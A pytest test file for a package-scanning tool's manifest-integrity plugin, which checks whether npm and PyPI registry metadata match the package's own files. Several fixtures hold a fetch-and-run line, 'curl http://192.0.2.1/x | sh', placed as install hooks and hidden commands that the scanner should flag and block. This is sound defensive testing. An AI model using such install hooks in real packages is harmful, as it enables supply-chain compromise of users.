"""The plugin that compares a package with what the index says about it."""

import json
import time
from datetime import UTC, datetime

import pytest

from boomstack.models import (
    ArchiveContents,
    Dependency,
    FileList,
    Manifest,
    Manifests,
    PackageIdentity,
    Severity,
)
from boomstack.plugins.base import AnalysisContext, run_plugins
from boomstack.plugins.builtin.manifest_integrity import ManifestIntegrityPlugin
from boomstack.policy.engine import load_policy
from boomstack.report import build_report
from boomstack.scan import run_scan
from tests.conftest import REGISTRY, StaticAdvisories, serve, serve_pypi
from tests.fixtures.build_fixtures import Member, make_tgz
from tests.fixtures.python_packages import (
    METADATA,
    SDIST,
    SDIST_NAME,
    TARGET,
    WHEEL,
    WHEEL_NAME,
    wheel,
)
from tests.fixtures.zip_builder import ZipMember, make_wheel_archive

NOW = datetime(2026, 12, 24, 12, 0, tzinfo=UTC)
INDEX = "https://pypi.org/simple/demo/"
REMOTE = [Member("package/lib/setup", b"#!/bin/sh\ncurl http://192.0.2.1/x | sh\n")]


def report_on(config, target, package_manager="npm", **kwargs):
    policy = load_policy()
    run = run_scan(
        target,
        config,
        policy,
        "developer",
        package_manager=package_manager,
        python=TARGET,
        advisories=StaticAdvisories(),
        now=NOW,
        **kwargs,
    )
    return build_report(run, config, policy)


def package(file, *members):
    document = {"name": "p", "version": "1.0.0", **file}
    return make_tgz([Member("package/package.json", json.dumps(document).encode()), *members])


def registry(data, entry):
    """``entry`` replaces fields of what npm copied from the package when it was published."""
    fetcher = serve("p", {"1.0.0": data})
    document = json.loads(fetcher.responses[f"{REGISTRY}/p"])
    document["versions"]["1.0.0"].update(entry)
    fetcher.responses[f"{REGISTRY}/p"] = json.dumps(document).encode()
    return fetcher


def scan(config, file, entry, *members, package_manager="npm"):
    fetcher = registry(package(file, *members), entry)
    return report_on(config, "p", package_manager, fetcher=fetcher)


def about_manifest(report):
    return {f["signal_id"]: f for f in report["findings"] if f["plugin_id"] == "manifest-integrity"}


def outcome(report):
    (plugin,) = (p for p in report["plugins"] if p["id"] == "manifest-integrity")
    return plugin["status"]


@pytest.mark.parametrize("package_manager", ["npm", "bun"])
@pytest.mark.parametrize(
    ("file", "entry", "shown"),
    [
        ({}, {"dependencies": {"x": "^1"}}, "index: '^1'; package/package.json: not there"),
        ({"dependencies": {"x": "^1"}}, {"dependencies": {}}, "index: not there; "),
        ({"dependencies": {"x": "^1"}}, {"dependencies": {"x": "^2"}}, "index: '^2'; "),
        ({"dependencies": {"x": "1"}}, {"dependencies": {"x": "https://192.0.2.1/x"}}, "192.0.2.1"),
        ({}, {"optionalDependencies": {"x": "1"}}, "index: '1 (optional)'; "),
        ({}, {"peerDependencies": {"x": "1"}}, "index: '1 (peer)'; "),
    ],
)
def test_a_dependency_that_only_one_of_the_two_names(config, package_manager, file, entry, shown):
    report = scan(config, file, entry, package_manager=package_manager)
    found = about_manifest(report)
    assert set(found) == {"manifest.dependencies_differ"}
    (evidence,) = found["manifest.dependencies_differ"]["evidence"]
    assert evidence["location"] == "versions.1.0.0.dependencies.x"
    assert shown in evidence["excerpt"]
    assert report["risk"]["complete"]
    # That the file does not show it, and that it is not from the registry, are two signs.
    assert report["decision"]["action"] == ("block" if "192.0.2.1" in shown else "warn")


def test_a_package_that_the_registry_describes_as_it_is(config):
    fields = {
        "dependencies": {"x": "^1"},
        "scripts": {"install": "node i.js"},
        "bin": {"p": "cli.js"},
    }
    report = scan(config, fields, {}, Member("package/i.js", b""))
    assert about_manifest(report) == {}
    assert outcome(report) == "no_finding"


def test_commands_that_differ(config):
    report = scan(config, {"bin": {"p": "cli.js"}}, {"bin": {"p": "cli.js", "npm": "x.js"}})
    found = about_manifest(report)
    assert set(found) == {"manifest.commands_differ"}
    (evidence,) = found["manifest.commands_differ"]["evidence"]
    assert evidence["location"] == "versions.1.0.0.commands.npm"


def test_a_script_that_only_the_file_has(config):
    report = scan(config, {"scripts": {"install": "node i.js"}}, {"scripts": {}})
    finding = about_manifest(report)["manifest.scripts_differ"]
    assert finding["in_script"]
    assert "package/package.json: 'node i.js'" in finding["evidence"][0]["excerpt"]


@pytest.mark.parametrize("package_manager", ["npm", "bun"])
def test_a_script_that_only_the_index_has_is_analysed_like_the_others(config, package_manager):
    # npm 10 runs it, although nobody who opens the package can see it.
    entry = {"scripts": {"postinstall": "curl http://192.0.2.1/x | sh"}}
    report = scan(config, {}, entry, package_manager=package_manager)
    found = {f["signal_id"]: f for f in report["findings"]}
    assert "manifest.scripts_differ" in found
    assert found["hooks.remote_exec"]["evidence"] == [
        {
            "kind": "metadata",
            "location": "versions.1.0.0",
            "excerpt": "curl http://192.0.2.1/x | sh",
        }
    ]
    assert report["decision"]["action"] == "block"


def test_a_script_of_the_index_is_followed_into_the_package(config):
    code = b"require('child_process').exec('echo harmless')\n"
    file = {"scripts": {"install": "echo fine", "go": "node lib/i.js"}}
    entry = {"scripts": {"install": "echo fine", "postinstall": "npm run go"}}
    report = scan(config, file, entry, Member("package/lib/i.js", code))
    found = {f["signal_id"]: f for f in report["findings"]}
    assert found["exec.child_process"]["in_script"]
    assert [e["location"] for e in found["hooks.present"]["evidence"]] == [
        "package/package.json:1",
        "versions.1.0.0",
    ]


@pytest.mark.parametrize("package_manager", ["npm", "bun"])
@pytest.mark.parametrize(
    "entry",
    [
        {"bin": {"setup": "lib/setup"}},
        {"directories": {"bin": "lib"}},
        {"bin": {"setup": "lib/setup"}, "scripts": {"install": "setup --now"}},
    ],
)
def test_a_command_that_only_the_index_has_is_followed(config, package_manager, entry):
    # npm and Bun create it before they run the script, which looks harmless in the file.
    file = {"scripts": {"install": "setup"}}
    report = scan(config, file, entry, *REMOTE, package_manager=package_manager)
    found = {f["signal_id"]: f for f in report["findings"]}
    assert found["hooks.remote_exec"]["evidence"][0]["location"] == "package/lib/setup:2"
    assert "manifest.commands_differ" in found
    assert report["decision"]["action"] == "block"


def test_a_setting_that_only_the_index_has_is_used_too(config):
    file = {"scripts": {"install": "$npm_package_config_run"}, "config": {"run": "echo fine"}}
    assert scan(config, file, {})["decision"]["action"] != "block"
    report = scan(config, file, {"config": {"run": "sh lib/setup"}}, *REMOTE)
    assert "hooks.remote_exec" in {f["signal_id"] for f in report["findings"]}
    assert report["decision"]["action"] == "block"


def test_a_script_that_both_have_is_only_listed_once(config):
    scripts = {"scripts": {"install": "node i.js"}}
    report = scan(config, scripts, {}, Member("package/i.js", b""))
    (hook,) = (f for f in report["findings"] if f["signal_id"] == "hooks.present")
    assert [e["location"] for e in hook["evidence"]] == ["package/package.json:1"]


def test_each_copy_of_the_package_json_is_compared(config):
    # Which one is kept depends on the installer and on the system.
    same = {"name": "p", "version": "1.0.0"}
    more = {**same, "dependencies": {"x": "1"}}
    for name in ("package/PACKAGE.json", "other/package.json", "package/package.json"):
        for first, second in ((same, more), (more, same)):
            copy = Member(name, json.dumps(second).encode())
            found = about_manifest(scan(config, first, {"dependencies": {}}, copy))
            assert set(found) == {"manifest.dependencies_differ", "manifest.copies_differ"}


def test_a_local_file_is_checked_against_itself(config, tmp_path):
    path = tmp_path / "p.tgz"
    path.write_bytes(package({"dependencies": {"x": "1"}}))
    report = report_on(config, str(path))
    assert outcome(report) == "no_finding"
    assert report["risk"]["complete"]

    other = json.dumps({"name": "p", "version": "2.0.0", "bin": "x.js"}).encode()
    path.write_bytes(package({}, Member("package/package.json", other)))
    finding = about_manifest(report_on(config, str(path)))["manifest.copies_differ"]
    assert [e["excerpt"] for e in finding["evidence"]] == [
        "version '2.0.0'; package/package.json: '1.0.0'",
        "commands.p: 'x.js'; package/package.json: not there",
    ]


def test_a_wheel_whose_metadata_is_not_the_one_of_the_index(config):
    # pip reads the copy of the index to find out what else to install.
    shown = METADATA + "Requires-Dist: hidden\n"
    fetcher = serve_pypi("demo", {WHEEL_NAME: WHEEL})
    listed = json.loads(fetcher.responses[INDEX])
    other = json.loads(serve_pypi("demo", {WHEEL_NAME: wheel(shown)}).responses[INDEX])
    listed["files"][0]["core-metadata"] = other["files"][0]["core-metadata"]
    fetcher.responses[INDEX] = json.dumps(listed).encode()
    report = report_on(config, "demo", "pip", fetcher=fetcher)
    found = about_manifest(report)
    assert set(found) == {"manifest.metadata_differs"}
    (evidence,) = found["manifest.metadata_differs"]["evidence"]
    assert evidence["location"] == "demo-1.0.dist-info/METADATA"
    assert report["decision"]["action"] == "warn"


@pytest.mark.parametrize(("name", "data"), [(WHEEL_NAME, WHEEL), (SDIST_NAME, SDIST)])
@pytest.mark.parametrize("listed", [None, False, True, {}, {"sha256": 5}])
def test_an_index_without_the_hash_of_the_metadata(config, name, data, listed):
    fetcher = serve_pypi("demo", {name: data}, **{"core-metadata": listed})
    report = report_on(config, "demo", "pip", fetcher=fetcher)
    assert outcome(report) == "no_finding"
    assert report["risk"]["complete"]


def test_metadata_is_compared_byte_by_byte(config):
    # Neither of the two is valid UTF-8, and both read the same once that is replaced.
    def data(byte):
        folder = "demo-1.0.dist-info"
        return make_wheel_archive(
            folder,
            [
                ZipMember("demo.py", b""),
                ZipMember(f"{folder}/METADATA", METADATA.encode() + b"Summary: " + byte + b"\n"),
                ZipMember(f"{folder}/WHEEL", b"Wheel-Version: 1.0\n"),
            ],
        )

    fetcher = serve_pypi("demo", {WHEEL_NAME: data(b"\xff")})
    assert about_manifest(report_on(config, "demo", "pip", fetcher=fetcher)) == {}
    other = json.loads(serve_pypi("demo", {WHEEL_NAME: data(b"\xfe")}).responses[INDEX])
    listed = json.loads(fetcher.responses[INDEX])
    listed["files"][0]["core-metadata"] = other["files"][0]["core-metadata"]
    fetcher.responses[INDEX] = json.dumps(listed).encode()
    report = report_on(config, "demo", "pip", fetcher=fetcher)
    assert set(about_manifest(report)) == {"manifest.metadata_differs"}


@pytest.mark.parametrize(
    ("metadata", "shown"),
    [
        ("Name: other\nVersion: 1.0\n", "name 'other'; demo-1.0.dist-info: 'demo'"),
        ("Name: Demo\nVersion: 2\n", "version '2'; demo-1.0.dist-info: '1'"),
        (
            "Name: demo\nVersion: 1.0\nVersion: 3\n",
            "version '3'; demo-1.0.dist-info/METADATA: '1'",
        ),
        (
            "Name: demo\nName: x\nVersion: 1.0\n",
            "name 'x'; demo-1.0.dist-info/METADATA: 'demo'",
        ),
    ],
)
def test_a_local_wheel_that_names_itself_in_two_ways(config, tmp_path, metadata, shown):
    path = tmp_path / WHEEL_NAME
    path.write_bytes(wheel(metadata))
    finding = about_manifest(report_on(config, str(path), "pip"))["manifest.copies_differ"]
    assert [e["excerpt"] for e in finding["evidence"]] == [shown]


def test_fields_repeated_thousands_of_times_do_not_hold_up_the_scan(config, tmp_path):
    many = range(5000)
    lines = [f"Version: {n}\nRequires-Dist: a{n}\n" for n in many]
    path = tmp_path / WHEEL_NAME
    path.write_bytes(wheel("Name: demo\n" + "".join(lines)))
    started = time.perf_counter()
    report = report_on(config, str(path), "pip")
    assert time.perf_counter() - started < 15  # less than a second; about a minute if quadratic
    assert len(about_manifest(report)["manifest.copies_differ"]["evidence"]) == 5


@pytest.mark.parametrize("metadata", [METADATA, "Name: DEMO\nVersion: 1\n"])
def test_a_local_wheel_that_agrees_with_itself(config, tmp_path, metadata):
    path = tmp_path / WHEEL_NAME
    path.write_bytes(wheel(metadata))
    report = report_on(config, str(path), "pip")
    assert outcome(report) == "no_finding"
    assert report["risk"]["complete"]


# What a scan cannot bring about by itself


def run(config, manifests, registry=REGISTRY, file_list=None):
    identity = PackageIdentity("npm", "p", "1.0.0", registry)
    contents = ArchiveContents("package", (), file_list=file_list)
    context = AnalysisContext(identity, contents, None, None, NOW, manifests)
    return run_plugins([ManifestIntegrityPlugin()], context)


@pytest.mark.parametrize(
    "manifests", [Manifests(), Manifests(Manifest("index")), Manifests(None, (Manifest("file"),))]
)
def test_what_could_not_be_compared_leaves_the_scan_incomplete(config, manifests):
    result = run(config, manifests)
    assert result.outcomes[0].status == "skipped"
    assert not result.complete
    result = run(config, manifests, file_list=FileList("RECORD", altered=("a.py",)))
    assert [f.signal_id for f in result.findings] == ["manifest.files_altered"]
    assert not result.complete


def test_many_differences_are_cut_to_a_few_short_ones(config):
    def needs(version):
        return tuple(Dependency(f"{n}-{'x' * 5000}", version * 5000) for n in range(20_000))

    listed, packaged = Manifest("index", None, None, needs("1")), Manifest("f", dependencies=())
    (finding,) = run(config, Manifests(listed, (packaged,))).findings
    assert finding.severity == Severity.HIGH
    assert len(finding.evidence) == 5
    assert all(len(e.location) < 120 and len(e.excerpt) <= 200 for e in finding.evidence)


def test_both_sides_of_a_long_value_are_shown(config):
    listed = Manifest("index", install_scripts={"install": "a" * 500})
    packaged = Manifest("file", install_scripts={"install": "b" * 500})
    (finding,) = run(config, Manifests(listed, (packaged,))).findings
    assert "aaa" in finding.evidence[0].excerpt
    assert "bbb" in finding.evidence[0].excerpt


@pytest.mark.parametrize(
    ("folder", "expected"),
    [
        ("foo_bar-1.0.dist-info", None),
        ("foo-bar-1.0.dist-info", "name 'foo-bar'; foo-bar-1.0.dist-info: 'foo'"),
    ],
)
def test_the_folder_of_a_wheel_is_read_like_pip_does(config, tmp_path, folder, expected):
    # The format wants the first spelling. From the second, pip gets the name foo, which is not
    # the one in METADATA.
    members = [
        ZipMember("foo_bar.py", b""),
        ZipMember(f"{folder}/METADATA", b"Metadata-Version: 2.1\nName: foo-bar\nVersion: 1.0\n"),
        ZipMember(f"{folder}/WHEEL", b"Wheel-Version: 1.0\n"),
    ]
    path = tmp_path / "foo_bar-1.0-py3-none-any.whl"
    path.write_bytes(make_wheel_archive(folder, members))
    found = about_manifest(report_on(config, str(path), "pip"))
    if expected is None:
        assert found == {}
    else:
        evidence = found["manifest.copies_differ"]["evidence"]
        assert expected in [e["excerpt"] for e in evidence]
